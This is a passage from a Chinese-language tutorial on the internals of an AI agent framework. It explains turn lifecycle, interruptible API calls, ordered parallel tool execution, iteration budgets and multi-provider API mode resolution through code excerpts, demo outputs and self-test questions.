    build. Row states ``missing``/``null``/``empty``/``present`` are logged and DB
    failures log at WARNING so silent prefix-cache misses show in ``agent.log``."""
    stored_prompt = None
    stored_state = "missing"
    session_row = None
    if conversation_history and agent._session_db:
        try:
            from agent.agent_init_session import agent_interface
            store = agent_interface(agent)
            if store is not None:
                record = store.sessions.get(agent.session_id)
                session_row = None if record is None else {
                    "system_prompt": record.system_prompt,
                    "tool_names": None if record.tool_pin is None else json.dumps(record.tool_pin),
                    "model_config": record.model_config,
                }
            else:
                session_row = agent._session_db.get_session(agent.session_id)
            if session_row is not None:
                raw_prompt = session_row.get("system_prompt")
                stored_state = "null" if raw_prompt is None else ("empty" if raw_prompt == "" else "present")
                stored_prompt = raw_prompt or None
```

mini 内核的九步对照。 `mini_hermes/loop.py` 把上述拆薄后的流程压成一个顺序可读的 `run_conversation`：第 1 步追加用户消息并落库；第 2 步确保冻结 prompt（首次构建发 `prompt_frozen`，之后复用发 `prompt_ready`）；第 3 步预检压缩；随后进入迭代循环，每轮先查预算、收集通知、组装请求、可中断调用、回填工具结果或收尾。

```
# ── mini_hermes/loop.py（第 307–331 行，文件共 465 行）
    def run_conversation(self, user_text: str) -> AgentResult:
        start_events = len(self.events)
        self._interrupt_event.clear()
        self.budget_exhausted = False
        self.interrupted = False

        # 1) 追加用户消息并持久化
        user_msg = M.user(user_text)
        self.messages.append(user_msg)
        self._persist(user_msg)

        # 2) 复用会话内冻结 prompt（首次构建）
        frozen = self._ensure_frozen()
        self._event("prompt_reused" if frozen.build_count == 1 and len(self.events) > 1 else "prompt_ready", chars=len(frozen.text))

        # 外部记忆召回：只在请求的 volatile 层注入，不落库
        recall = self.memory_manager.prefetch_all(user_text, session_id=self.session_id)

        # 3) 预检压缩（50%）
        if self.compressor.should_compress_preflight(self.messages):
            res = self.compressor.compress(
                self.messages, reason="preflight", session_id=self.session_id, session_store=self.session_store,
                on_pre_compress=lambda msgs: self.memory_manager.on_pre_compress(msgs),
            )
            self._apply_compaction(res)
```

逐步对照如下：

1. 追加用户消息并持久化：`M.user(user_text)` 入 `self.messages`，再 `_persist` 追加到会话库。真实工程在 `persist_user_message` 等参数里区分落库与展示元数据，mini 版只保留消息本体。

2. 复用缓存 prompt：`_ensure_frozen` 首次从身份、SOUL、工具指引、技能索引、上下文文件、记忆快照、日期行构建 `FrozenPrompt`；再次进入直接复用。事件名 `prompt_reused` / `prompt_ready` 表达“是否本轮已构建过”。

3. 预检压缩：`compressor.should_compress_preflight` 按压力判断；触发时先刷记忆再压缩，压缩结果由 `_apply_compaction` 换入 `self.messages`，必要时切到子会话（第 11 章展开）。

4. 按模式构建 API 消息：`_build_request` 把冻结文本包成 system 消息，再拼上 `self.messages`；临时通知层贴到最后一条 user 消息；Anthropic 模式下由 `CachePlan` 打缓存断点。

5. 注入临时层：预算剩余不足一成、上下文压力超过 40%、外部记忆召回内容，都作为 `<system-notice>` 贴到本轮最后一条 user 消息上，不回写 system prompt、不进历史。

6. 缓存标记：仅 Anthropic 模式把 system 拆成带 `cache_control` 的 blocks，并在最后一条非 system 消息打移动断点。

7. 可中断 API 调用：`_interruptible_api_call` 后台线程发请求，主线程轮询中断事件；返回 `None` 即视为被中断，丢弃本次响应（第 7 章展开）。

8. 工具调用回环：响应带 `tool_calls` 时，先把 assistant 工具调用消息落库，再执行工具、按序回填 tool 结果，`continue` 回到循环顶部；事件依次是 `tool_calls`、`tool_result`。

9. 纯文本收尾：无工具调用时，最终答复包成 assistant 消息落库，发 `final` 事件；轮末 `memory_manager.sync_all` 同步外部记忆提供者，`AgentResult` 携带压缩、中断、预算耗尽、是否回退等状态位返回。

状态写入与轮末收尾。 生命周期里有几处写入点值得单独记住：用户消息、assistant 工具调用消息、tool 结果、最终 assistant 答复都会即时落库，保证进程崩溃后会话可恢复；被中断丢弃的响应不落库。轮末 `memory_manager.sync_all` 把本轮对话同步给外部记忆提供者（真实工程还有后台复盘 fork，mini 版不自动发起）。`AgentResult` 汇总四类状态位：`compressed`（本轮是否发生压缩）、`interrupted`（是否被中断）、`budget_exhausted`（预算是否耗尽）、`fallback_used`（是否走过回退），外加 `iterations`（预算消耗次数）、`events`（本轮事件切片）和 `messages`（当前历史副本）。调用方（Gateway、CLI、测试断言）不直接读 agent 内部字段，而是读这个结果对象，这也是门面层隔离内部状态的一部分。

事件骨架的可观测作用。 每一步都对应一条带序号的事件：`step` 记录第几次迭代与当前消息数，`request` 记录 API 模式、消息条数、通知条数与缓存断点数量，`api_call` 记录本次调用的 provider 与是否回退，`tool_calls`/`tool_result` 记录工具名与结果字符数，`final` 收尾。排障时先按事件序列判断卡在哪一步：没有 `request` 说明卡在装请求或预检压缩；有 `request` 没有 `api_call` 说明模型调用阶段出错；有 `tool_calls` 没有对应 `tool_result` 说明工具执行异常。真实工程侧这些事件对应 `turn_observer_lifecycle.py` 的观察器、`stream_delivery.py` 的流式下发与 `activity_tracking.py` 的用量统计。

门面 `chat` / `run_conversation` 的差异与真实拆分。 真实工程里一轮的细节被分到 `agent/turn_*.py` 一组文件：`turn_request_assembly.py` 装请求、`turn_api_call.py` 发模型调用、`turn_tool_round.py` 执行工具回合、`turn_context_compaction.py` 管压缩、`turn_final_response.py` 与 `turn_finalizer.py` 收尾落库。mini 版把这些压进 `run_conversation` 的一个 `while True` 循环，目的是让你先看清状态流转，再按图索骥回到真实文件。

为什么这样设计 / 代价是什么。 把门面（返回值包装）、循环（状态机）、回合片段（职责文件）分层，是为了让 Gateway、CLI、ACP、Cron 等多个入口复用同一套循环，而不必各自写一遍落库与收尾；代价是真实代码被拆到 40 多个 `turn_*.py` 文件里，初次追踪一条消息的调用链要在 mixin 转发与模块导入之间跳多次。另一个设计取舍是“prompt 会话内冻结”：换来上游前缀缓存稳定，代价就是会话中途改写记忆不会立刻反映到本轮 prompt（第 10 章详述冲突与解法）。

### 四、动手验证

运行：

```
python demos\run_all.py --check demo_06_turn_lifecycle
```

或直接：

```
python demos\demo_06_turn_lifecycle.py
```

快照 `outputs/expected/demo_06_turn_lifecycle.txt` 关键输出：

```
- iterations（预算消耗）: 2
- 历史条数: 4
- 历史角色序列: ['user', 'assistant', 'tool', 'assistant']
- 事件骨架: ['prompt_frozen', 'prompt_ready', 'step', 'request', 'api_call', 'tool_calls', 'tool_result', 'step', 'request', 'api_call', 'final']
```

第一条脚本化响应发起一次 `memory` 工具调用，第二条才给纯文本答复，因此历史恰好是 `user → assistant(tool_calls) → tool → assistant` 四条，事件骨架两轮 `step/request/api_call` 对应两次模型调用；`compressed / interrupted / budget_exhausted / fallback_used` 四个状态位在本轮均为 `False`。

### 五、自测题与答案

1. 一轮对话里用户消息落库发生在哪一步？工具结果和最终答复是否同样落库？

答案：第 1 步追加用户消息即 `_persist` 落库；工具回填消息、最终 assistant 答复在第 8、9 步分别 `_persist`。被中断丢弃的部分响应不落库，避免脏历史污染（见 `loop.py` 中 `resp is None` 分支不写 `self.messages`）。

2. `prompt_frozen` 与 `prompt_ready` 两个事件分别在什么时机发出？为什么要区分？

答案：首次构建冻结 prompt 发 `prompt_frozen`；会话内再次进入 `run_conversation` 复用已构建文本发 `prompt_ready`（mini 版另在复用计数上区分 `prompt_reused`）。区分是为了在日志与可观测里识别“本轮是否发生了缓存未命中式的重建”，对应真实工程 `_restore_or_build_system_prompt` 的 `missing/null/empty/present` 行状态。

3. 临时通知（预算警告、上下文压力）为什么不写回 system prompt？

答案：这类信息每轮都可能变，写进 system 会破坏 stable 层字节稳定性，打掉上游前缀缓存；因此只作为 `<system-notice>` 贴到本轮最后一条 user 消息，请求结束即丢弃，不进历史、不回写冻结文本（`mini_hermes/prompt.py` 的 `VolatileLayer.applied`）。

4. 面试追问：真实工程把一轮拆到 `agent/turn_*.py` 一组文件，而 mini 内核压成一个循环，这种拆分解决了什么问题？代价是什么？

答案：拆分让请求装配、API 调用、工具回合、压缩、收尾各自由独立文件维护，便于叠加重试、观察器、缓存预热等横切逻辑，且多入口复用同一循环；代价是调用链被 mixin 转发和模块导入打散，排障需要按 `turn_*` 职责表逐个定位，初读成本高。mini 版先给单循环心智模型，正是为了降低这份初读成本。

## 第 7 章 可中断调用、工具并发与预算

本章讲循环里三件和“可控执行”相关的机制：API 调用如何在后台线程发起、主线程等待中断信号而不阻塞；多个工具如何在线程池里并发执行、结果又严格按原调用顺序回填；迭代预算（IterationBudget）如何在父子代理间各自计数、耗尽后以什么状态收尾。对应案例 `demos/demo_07_interrupt_parallel_budget.py`，快照 `outputs/expected/demo_07_interrupt_parallel_budget.txt`，内核模块 `mini_hermes/loop.py`、`mini_hermes/message.py`。

### 一、本章目标与前置

1. 目标 1：看懂 `_interruptible_api_call` 的“后台线程 + 主线程轮询 `threading.Event`”结构，理解中断后部分响应为何不能进历史。

2. 目标 2：掌握工具并发的保序回填规则：线程池并发、future 列表顺序即原调用顺序；交互类工具强制串行；工具对必须成对不拆。

3. 目标 3：理解 `IterationBudget` 的线程安全 consume/refund 语义、父子各自一份的预算模型，以及耗尽路径的状态位与答复文案。

前置：第 6 章的单轮生命周期；需要读 `mini_hermes/loop.py` 的 `_interruptible_api_call`、`_run_tools`、`IterationBudget`，以及 `mini_hermes/message.py` 的 `validate_alternation`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 中断事件（interrupt event） | 主线程与后台线程之间用 `threading.Event` 传递的“停止本轮”信号 | `_interrupt_event` |
| 部分响应（partial response） | 被中断时模型尚未采纳的流式/半成品答复，必须丢弃 | 中断分支 `resp is None` |
| 工具并发（parallel tools） | 同一回合多个无依赖工具在线程池里同时执行 | `ThreadPoolExecutor` |
| 保序回填（ordered refill） | 工具结果按 assistant 工具调用的原始顺序写回历史，而非完成顺序 | `_run_tools` 的 futures 顺序 |
| 交互工具（interactive tool） | 需要向用户提问的工具（如 `clarify`/`ask_user`），强制串行执行 | `interactive` 集合 |
| 迭代预算（IterationBudget） | 线程安全的 consume/refund 计数器，限制一轮内模型调用次数 | `iteration_budget.py` |
| 预算耗尽（budget exhausted） | 超过 `max_turns` 后停止循环、给出停止答复的路径 | `budget_exhausted` 事件与状态位 |

### 三、真实源码逐段讲解

可中断调用：后台线程发请求，主线程轮询信号。 真实工程的中断控制分散在 `agent/interrupt_control.py`、`interrupt_scope.py`、`turn_interrupt_exit.py` 一组文件；mini 内核把它压成 `_interruptible_api_call`：worker 线程把调用结果或异常放进一个字典盒子，主线程循环 `t.join(0.005)` 短暂等待，期间反复检查 `_interrupt_event`；一旦事件被置位，直接返回 `None`，盒子里那份响应不再取用。

```
# ── mini_hermes/loop.py（第 207–227 行，文件共 465 行）
    def _interruptible_api_call(self, api_messages: list[dict[str, Any]], tools: list[dict[str, Any]]) -> LLMResponse | None:
        """后台线程发请求，主线程监听中断；中断后丢弃本次响应，不污染历史。"""
        box: dict[str, Any] = {}

        def worker() -> None:
            try:
                box["resp"] = self._raw_complete(api_messages, tools)
            except Exception as exc:  # noqa: BLE001 - 交回主线程分类
                box["err"] = exc

        t = threading.Thread(target=worker, name="hermes-api-call", daemon=True)
        t.start()
        while t.is_alive():
            if self._interrupt_event.is_set():
                return None
            t.join(0.005)
        if self._interrupt_event.is_set():
            return None
        if "err" in box:
            raise box["err"]
        return box["resp"]
```

这里有一条硬契约：中断后丢弃部分响应，绝不污染历史。 模型在被打断前可能已经产出半段文本或半截工具调用，如果把它写进 `self.messages`，历史就会出现孤立的 assistant 消息或未应答的 tool_call，违反严格交替规则（`validate_alternation` 的 R2/R3）。因此 mini 内核在 `resp is None` 分支只发 `interrupted` 事件、置 `interrupted` 状态位，历史保持原样。demo 断言历史只剩 user 一条、事件含 `interrupted`，正是在验证这条契约。

工具并发：线程池并发，future 顺序保序回填。 真实工程的工具回合在 `agent/turn_tool_round.py`、`tool_dispatch_helpers.py`、`tool_batch_publication.py` 一带；mini 版的 `_run_tools` 规则是：单个工具直接在主线程执行；多个工具且不含交互工具时，用 `ThreadPoolExecutor(max_workers=min(4, n))` 并发提交，`futures` 列表按原调用顺序构造，再逐个 `f.result()` 取回结果——谁先完成不影响回填顺序，因为 future 与调用项一一对应。含 `clarify`/`ask_user` 等交互工具时整批退回串行，避免多个提问同时打断用户。

```
# ── mini_hermes/loop.py（第 274–288 行，文件共 465 行）
    def _run_tools(self, tool_calls: list[dict[str, Any]]) -> list[dict[str, Any]]:
        """单个工具主线程执行；多个工具并发但按原调用顺序回填；clarify 等交互工具强制串行。"""
        names = [tc["function"]["name"] for tc in tool_calls]
        interactive = {"clarify", "ask_user"}
        if len(tool_calls) > 1 and not (interactive & set(names)):
            with ThreadPoolExecutor(max_workers=min(4, len(tool_calls))) as pool:
                futures = [pool.submit(self._exec_one_tool, tc) for tc in tool_calls]
                ordered = [f.result() for f in futures]   # future 列表顺序 = 原调用顺序
        else:
            ordered = [self._exec_one_tool(tc) for tc in tool_calls]
        out: list[dict[str, Any]] = []
        for i, (call_id, name, text) in enumerate(ordered):
            self._event("tool_result", index=i, name=name, chars=len(text), ok=not text.startswith("Error: "))
            out.append(M.tool_result(call_id, name, text))
        return out
```

保序回填不是锦上添花，而是消息协议的硬要求：assistant 消息里的多个 tool_call 各带 `id`，紧随其后的 tool 消息必须按同一 `id` 顺序逐条应答（消息规则 R3）。若按完成顺序回填，tool 消息的 `tool_call_id` 就会与 pending 队列错位，`validate_alternation` 报“顺序或 id 不匹配”。demo 用三个不同 sleep 的 handler（0.06 / 0.03 / 0.01 秒）验证：完成顺序是 t3→t2→t1，回填顺序仍是 c1→c2→c3，且全历史交替合法。

迭代预算：线程安全计数，父子各自一份。 真实源码 `agent/iteration_budget.py:26` 的 `IterationBudget` 与 mini 版同构：`consume` 在锁内判断是否已达上限、达标返回 `False`；`refund` 归还一次计数（真实工程里 `execute_code` 这类程序化工具调用不占预算，走 refund）；`used`/`remaining` 都是锁内读取。

```
# ── hermes-agent/agent/iteration_budget.py（第 26–57 行，文件共 67 行）
class IterationBudget:
    """Thread-safe iteration counter; ``execute_code`` (programmatic tool calling)
    iterations are refunded via :meth:`refund` so they don't eat into the budget."""

    def __init__(self, max_total: int):
        self.max_total = max_total
        self._used = 0
        self._lock = threading.Lock()

    def consume(self) -> bool:
        """Try to consume one iteration.  Returns True if allowed."""
        with self._lock:
            if self._used >= self.max_total:
                return False
            self._used += 1
            return True

    def refund(self) -> None:
        """Give back one iteration (e.g. for execute_code turns)."""
        with self._lock:
            if self._used > 0:
                self._used -= 1

    @property
    def used(self) -> int:
        with self._lock:
            return self._used

    @property
    def remaining(self) -> int:
        with self._lock:
            return max(0, self.max_total - self._used)
```

父子代理预算模型有个关键点：父代理与子代理各持一份独立预算，父的上限是 `max_turns`，子代理的上限是 `delegation.max_iterations`，两者相加可以超过父代理上限——子代理在自己的额度内自由迭代，不会因为父代理快用完就被掐断。mini 内核 `spawn_child` 用 `max_iterations or self.config.delegation_max_iterations`（默认 50）给子代理单独建 `IterationBudget`。

口径说明：文档/`AGENTS.md` 常写“`max_turns` 默认 500”；锁定源码 `hermes_cli/config.py` 的 `resolve_turn_limit` 在未配置时解析为不限（`TURN_LIMIT_UNLIMITED`），500 是 `AGENTS.md` 文档口径。mini 教学镜像按 500 取默认值，`HermesConfig.max_turns=500`；demo 里分别用 `max_turns=1`、`max_turns=2` 复现耗尽路径。

耗尽路径：不再调模型，给出停止答复。 循环顶部每次先 `consume`；返回 `False` 即置 `budget_exhausted`，发 `budget_exhausted` 事件（记录 `used`/`max`），写入一条说明性 assistant 答复并落库，`break` 退出，不再发模型请求。demo 第 c 段脚本化模型连续三次返回工具调用，`max_turns=2` 时第二次循环顶部耗尽，`iteration_budget.used == 2`。

中断的两类来源与清理。 真实工程里中断既可能来自用户主动停止（CLI 回车、Gateway 停止指令），也可能来自回合级别的取消信号（平台断开、父代理取消委派）；`interrupt_control.py` 维护回合内的中断作用域，`turn_interrupt_exit.py` 负责退出时清理在途的工具执行与流式句柄。mini 版用一个 `threading.Event` 表达同样语义：`interrupt()` 置位后，当前在途的 API 调用在下一次轮询点被发现，worker 线程作为 daemon 线程结束，盒子里残留的响应直接丢弃。需要强调的是，中断只停止本轮，不清除会话记忆与已落库历史；下一轮进入时 `_interrupt_event.clear()` 复位，重新开始。

并发执行的边界与共享状态。 线程池里跑的工具分两类：agent 内建工具（memory、session_search、todo、delegate_task）走 `_run_agent_loop_tool`，外部注册工具走审批管线 `pipeline.call`。并发时共享状态只有两条路径要注意：记忆仓库与会话库由锁保护，审批管线自身串行化需要人工确认的动作；工具 handler 内部若再写全局状态，属于 handler 自己的责任。真实工程 `tool_executor.py` 还给每个工具调用带超时与截止期（`tool_executor_deadline.py`），防止单个慢工具拖住整批并发；mini 版未实现超时，教学上以固定 sleep 演示保序。

预算口径补充。 真实 `allows_another_model_call` 判断“能否再调一次模型”：在 `max_iterations` 内且预算有剩余，或预算耗尽后的那一次 grace call（宽限调用）；`refund` 把程序化工具占用的计数归还，使代码执行类迭代不挤占对话预算。mini 版没有 grace call 与 refund 之外的归还语义，耗尽即停，停止答复明确写出“已完成的工具结果均已保留”，避免用户误以为结果丢失。

为什么这样设计 / 代价是什么。 中断用“后台线程 + 事件轮询”而不是在请求线程里硬阻塞，是为了让主线程能随时响应中断信号、Gateway 插话与停止指令；代价是请求被包了一层线程，异常要跨线程回传，流式回调与线程局部状态需要额外处理。并发工具换来回填时延下降，代价是保序回填必须靠 future 顺序保证，且共享状态（如记忆写库、审批管线）要走线程安全路径；交互工具被迫串行，正是为了避免并发提问造成状态混乱。预算耗尽兜底防止工具死循环把额度打光，代价是长任务在额度边界被硬性截断，需要用说明性答复把“哪些结果已保留”讲清楚。

### 四、动手验证

运行：

```
python demos\run_all.py --check demo_07_interrupt_parallel_budget
```

或直接：

```
python demos\demo_07_interrupt_parallel_budget.py
```

快照 `outputs/expected/demo_07_interrupt_parallel_budget.txt` 关键输出：

```
- 历史只剩 user 一条（部分响应未落库）: True
- 回填 tool_call_id 顺序: ['c1', 'c2', 'c3']
- 全历史交替合法: True
- iteration_budget.used: 2
- 耗尽事件记录: {"i": 12, "max": 2, "type": "budget_exhausted", "used": 2}
```

中断段历史角色序列为 `['user']`；并行段三个工具结果按 c1/c2/c3 回填；预算段事件骨架含 `budget_exhausted`，停止答复前缀为“（迭代预算已耗尽：本轮在”。

### 五、自测题与答案

1. 中断信号由谁置位？为什么中断后不能把后台线程拿到的响应写进历史？

答案：外部（用户停止、Gateway 指令或 demo 脚本在 worker 内）调用 `interrupt()` 置位 `_interrupt_event`；后台响应属于未被采纳的半成品，写入历史会产生孤立 assistant 消息或未应答 tool_call，破坏严格交替，因此丢弃并只发 `interrupted` 事件（`loop.py` 的 `resp is None` 分支）。

2. 三个工具并发执行，为什么回填顺序仍等于调用顺序？如果按完成顺序回填会出什么问题？

答案：`futures` 按工具调用列表顺序提交，回填时按同一列表顺序 `f.result()` 取回，与完成先后无关。按完成顺序回填会使 tool 消息的 `tool_call_id` 偏离 pending 队列顺序，`validate_alternation` 报 R3 顺序/id 不匹配。

3. 为什么 `clarify` 这类交互工具不参与并发？

答案：它需要向用户提问并等待回答，并发多个提问会让用户面对多个待答问题、状态互相覆盖；`_run_tools` 检测到交互工具名即整批退回串行执行。

4. 面试追问：父子代理的迭代预算是共享还是各自独立？这种设计对子代理长任务有什么好处？

答案：各自一份独立 `IterationBudget`，父额度是 `max_turns`，子额度是 `delegation.max_iterations`（mini 默认 50），相加可超父上限。好处是子代理在自己额度内可以多轮迭代完成委派任务，不会因子代理工具链较长就被父预算连带掐断；代价是父无法直接约束子的总调用量，需要在子代理侧再设边界与深度限制（`depth` 控制不可再委派）。

## 第 8 章 多 Provider 与三种 API 模式

本章讲模型接入的收敛层：内部全程只维护一种 OpenAI 风格的统一消息格式，发请求前按解析出的 `api_mode` 转成对应 provider 的 wire 格式，响应再还原成统一 `LLMResponse`；模式选择走“显式参数 → provider 检测 → base_url 启发式 → 默认”的固定链路。对应案例 `demos/demo_08_three_api_modes.py`，快照 `outputs/expected/demo_08_three_api_modes.txt`，内核模块 `mini_hermes/provider.py`。

### 一、本章目标与前置

1. 目标 1：说清三种 `api_mode`（`chat_completions` / `codex_responses` / `anthropic_messages`）各自的请求消息结构差异。

2. 目标 2：掌握 `resolve_api_mode` 的四级优先级与每一级的判定依据（explicit / provider / base_url / default）。

3. 目标 3：理解 `to_wire` / `from_wire` 的双向转换职责，以及内部统一消息格式为什么能把多 provider 适配成本收敛到一层。

前置：第 0.3 节的统一消息格式与工具调用协议；需要读 `mini_hermes/provider.py` 的 `to_wire`、`from_wire`、`resolve_api_mode`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| API 模式（api_mode） | 目标 provider 使用的线协议：Chat Completions、Responses、Anthropic Messages 三选一 | `RuntimeProvider.api_mode` |
| wire 格式（wire format） | 发给具体 provider 请求体里的消息/工具结构 | `to_wire` 输出 |
| 统一消息（internal message） | 内部全程使用的 OpenAI 风格 `list[dict]`，角色 system/user/assistant/tool | `message.py` |
| 模式解析（mode resolution） | 按显式 → provider → base_url → 默认的顺序确定 api_mode | `resolve_api_mode` |
| 响应还原（from wire） | 把三种响应体结构解析回统一 `LLMResponse` | `from_wire` |
| 凭据池（CredentialPool） | 同一 provider 多把 key 的轮换容器，供 401/403 刷新使用 | 第 9 章展开 |
| 运行期 provider（runtime provider） | 所有入口共用的解析结果：provider 名、模型、base_url、模式、凭据池 | `resolve_runtime_provider` |

### 三、真实源码逐段讲解

三种模式的消息结构。 `chat_completions` 是最接近内部格式的形态：请求体保留 `messages` 数组，assistant 的 `tool_calls` 原样携带，工具定义包成 `{"type": "function", "function": {...}}`。`codex_responses`（Responses API）把历史展开成 `input` items：system 转 `developer` 角色，user 内容包成 `input_text`，assistant 文本包成 `output_text`，工具调用是 `function_call` 项，工具结果是 `function_call_output` 项。`anthropic_messages` 则把 system 从消息数组里抽离成独立的 `system` 字段，assistant 工具调用变成 `tool_use` 块，tool 结果必须并入 user 消息里的 `tool_result` 块（连续多条 tool 结果要合并进同一条 user）。

```
# ── mini_hermes/provider.py（第 99–129 行，文件共 365 行）
def to_wire(mode: str, messages: list[dict[str, Any]], tools: list[dict[str, Any]] | None = None) -> dict[str, Any]:
    """把内部 OpenAI 风格消息转成指定 API 模式的请求体（不含模型/凭据字段）。"""
    tools = tools or []
    if mode == "chat_completions":
        clean = []
        for m in messages:
            row = {k: v for k, v in m.items() if k in ("role", "content", "tool_calls", "tool_call_id", "name")}
            if row.get("role") == "assistant" and not row.get("tool_calls"):
                row.pop("tool_calls", None)
            clean.append(row)
        return {"messages": clean, "tools": [{"type": "function", "function": t} for t in tools]}

    if mode == "codex_responses":
        items: list[dict[str, Any]] = []
        for m in messages:
            role = m["role"]
            if role == "system":
                items.append({"role": "developer", "content": M.content_text(m)})
            elif role == "user":
                items.append({"role": "user", "content": [{"type": "input_text", "text": M.content_text(m)}]})
            elif role == "assistant":
                if M.content_text(m):
                    items.append({"role": "assistant", "content": [{"type": "output_text", "text": M.content_text(m)}]})
                for tc in m.get("tool_calls") or []:
                    items.append({
                        "type": "function_call", "call_id": tc["id"],
                        "name": tc["function"]["name"], "arguments": tc["function"]["arguments"],
                    })
            elif role == "tool":
                items.append({"type": "function_call_output", "call_id": m["tool_call_id"], "output": M.content_text(m)})
        return {"input": items, "tools": [{"type": "function", "name": t["name"], "parameters": t.get("parameters", {})} for t in tools]}
```

模式解析的四级优先级。 真实工程的解析在 `agent/agent_init.py:281` 的 `_resolve_api_mode`，是一条“先匹配先胜”的阶梯：先看是否实际路由到 OpenAI 兼容端点；再看显式传入的 `api_mode` 是否属于已知模式集合（含插件注册的自定义传输）；之后按 provider 名改写（`openai-codex`/`xai` 走 Responses，`anthropic` 或 `api.anthropic.com` 走 Messages，bedrock 走 Converse）；最后才由 base_url 主机名启发式判断，都不命中落到 `chat_completions`。源码注释特别强调：URL 驱动的判断必须放在最后，保证 provider 名改写优先；`meta` 这类 provider 不按名字强制 Responses，是因为配置里它可能指向任意 OpenAI 兼容端点（ issue #63425）。

```
# ── hermes-agent/agent/agent_init.py（第 281–315 行，文件共 2145 行）
def _resolve_api_mode(agent, api_mode, provider_name, base_url):
    """Set ``agent.api_mode`` (and provider rewrites) — ordered ladder, first match wins."""
    from hermes_cli.providers import is_actual_route
    from agent.transports import registered_api_modes
    host, url = agent._base_url_hostname, agent._base_url_lower
    if is_actual_route(agent.provider, base_url):
        agent.api_mode = "chat_completions"
    elif api_mode in _EXPLICIT_API_MODES or (api_mode and api_mode in registered_api_modes()):
        # A provider plugin's own dialect (``register_transport(api_mode, cls)``) is as explicit
        # as the in-tree modes; rewriting it to chat_completions silently dropped its transport.
        agent.api_mode = api_mode
    elif agent.provider in {"openai-codex", "xai", "xai-oauth"}:
        agent.api_mode = "codex_responses"
    elif provider_name is None and host == "chatgpt.com" and "/backend-api/codex" in url:
        agent.api_mode = "codex_responses"
        agent.provider = "openai-codex"
    elif provider_name is None and host == "api.x.ai":
        agent.api_mode = "codex_responses"
        agent.provider = "xai"
    elif agent.provider == "anthropic" or (provider_name is None and host == "api.anthropic.com"):
        agent.api_mode = "anthropic_messages"
        agent.provider = "anthropic"
    elif url.rstrip("/").endswith("/anthropic"):
        # Third-party Anthropic-compatible endpoints (MiniMax, DashScope) end in /anthropic.
        agent.api_mode = "anthropic_messages"
    elif agent.provider == "bedrock" or (
        host.startswith("bedrock-runtime.") and base_url_host_matches(url, "amazonaws.com")
    ):
        agent.api_mode = "bedrock_converse"
    elif agent.provider in {"nous", "nous-portal", "nousresearch"}:
        # Portal is dual-wire (anthropic/* → Messages, else chat_completions); covers direct
        # AIAgent construction without a resolved runtime.
        from hermes_cli.providers import nous_api_mode
        agent.api_mode = nous_api_mode(agent.model)
    else:
```

mini 版把这条阶梯压缩成 `resolve_api_mode`，返回 `(mode, basis)`，`basis` 标明依据来自哪一级，便于测试与排障：

```
# ── mini_hermes/provider.py（第 234–255 行，文件共 365 行）
def resolve_api_mode(
    explicit: str | None = None,
    provider: str | None = None,
    model: str | None = None,
    base_url: str | None = None,
) -> tuple[str, str]:
    """返回 (api_mode, 依据)。真实工程里这条四级阶梯在 agent/agent_init.py 的 _resolve_api_mode()。"""
    if explicit:
        if explicit not in API_MODES:
            raise ValueError(f"不支持的 api_mode: {explicit}")
        return explicit, "explicit"
    key = (provider or "").strip().lower()
    if key in PROVIDER_API_MODES:
        return PROVIDER_API_MODES[key], "provider"
    url = (base_url or "").lower()
    if "api.anthropic.com" in url:
        return "anthropic_messages", "base_url"
    if "chatgpt.com/backend-api/codex" in url or "/codex/responses" in url or url.endswith("/responses"):
        return "codex_responses", "base_url"
    if url:
        return "chat_completions", "default"
    return DEFAULT_MODE, "default"
```

双向转换：`to_wire` 出去，`from_wire` 回来。 内部消息格式保持稳定，是多 provider 适配的支点：`to_wire(mode, messages, tools)` 只负责出向转换，`from_wire(mode, wire)` 负责入向还原——Chat Completions 读 `choices[0].message`，Responses 遍历 `output` 里的 `message`/`function_call`/`reasoning` 项，Anthropic 遍历 `content` 里的 `text`/`tool_use`/`thinking` 块；用量字段也做了口径对齐（`prompt_tokens` ↔ `input_tokens`，`completion_tokens` ↔ `output_tokens`）。reasoning（思考链）在三种模式里分别落在 `reasoning_content`、`reasoning.summary`、`thinking` 块，还原后统一进 `LLMResponse.reasoning`，回放时再按 provider 策略决定是否上送。

Provider 解析与凭据池复用。 真实工程在入口初始化阶段解析运行期 provider：provider 别名、模型、base_url、凭据（OAuth 或 key 池）一起确定，CLI、Gateway、ACP、Cron、子代理各入口复用同一条解析路径。mini 版 `resolve_runtime_provider` 把模式解析、凭据池构造、`RuntimeProvider` 装配收在一起；`RuntimeProvider.complete` 内部先 `to_wire` 再调模型实现，响应回来后标注 provider 名。真实工程侧 provider 注册表、凭据来源与 OAuth 刷新分散在 `agent/provider_registry.py`、`agent/credential_pool/`、`agent/credential_sources.py` 等模块，mini 版只保留 key 列表轮换这一最小形态。

18+ provider 与别名。 真实工程支持 18 家以上 provider，内置别名映射把 `claude` 归到 anthropic、`codex` 归到 Responses 等；provider 名识别不到时，再靠 base_url 主机名兜底。这种“别名表 + URL 启发式”的双层识别，解决的是用户配置里 provider 名缺失或写错时仍能选对线协议的问题。

内部消息的合法形态。 转换之前，内部历史本身必须满足严格交替：system 只在最前；带 tool_calls 的 assistant 之后只能接逐条应答的 tool 消息；纯文本 assistant 之后才允许接 user；不允许连续两条 user、连续两条纯文本 assistant，结尾必须是 assistant 纯文本答复。这条契约由 `message.validate_alternation` 校验，第 0.3 节已展开。正因为转换假设输入合法，`to_wire` 不再做序列修复；真实工程在出向前还有 `sanitize_api_messages` 一类清理步骤，修复残留孤儿消息，mini 版把这一步留给压缩段的工具对清理处理。

三种模式的响应字段对照。 出向之外，入向还原的字段差异同样要对齐：Chat Completions 的 finish_reason 是 `stop`/`tool_calls`，Responses 没有独立 finish_reason，由是否存在 `function_call` 推断，Anthropic 是 `stop_reason`（`end_turn`/`tool_use` 等）。reasoning 载体不同：OpenAI 系在消息的 `reasoning_content` 或独立 reasoning 字段，Responses 在 `reasoning` 项的 `summary` 数组，Anthropic 在 `thinking` 块；还原进 `LLMResponse.reasoning` 后，回放历史时是否带上思考链由 provider 策略决定——带上去会增加输入 token，不带则丢失反思过程。用量口径上，Chat Completions 用 `prompt_tokens`/`completion_tokens`，Responses 与 Anthropic 用 `input_tokens`/`output_tokens`，`from_wire` 统一映射到 `prompt_tokens`/`completion_tokens`，上层成本统计只认一套字段。

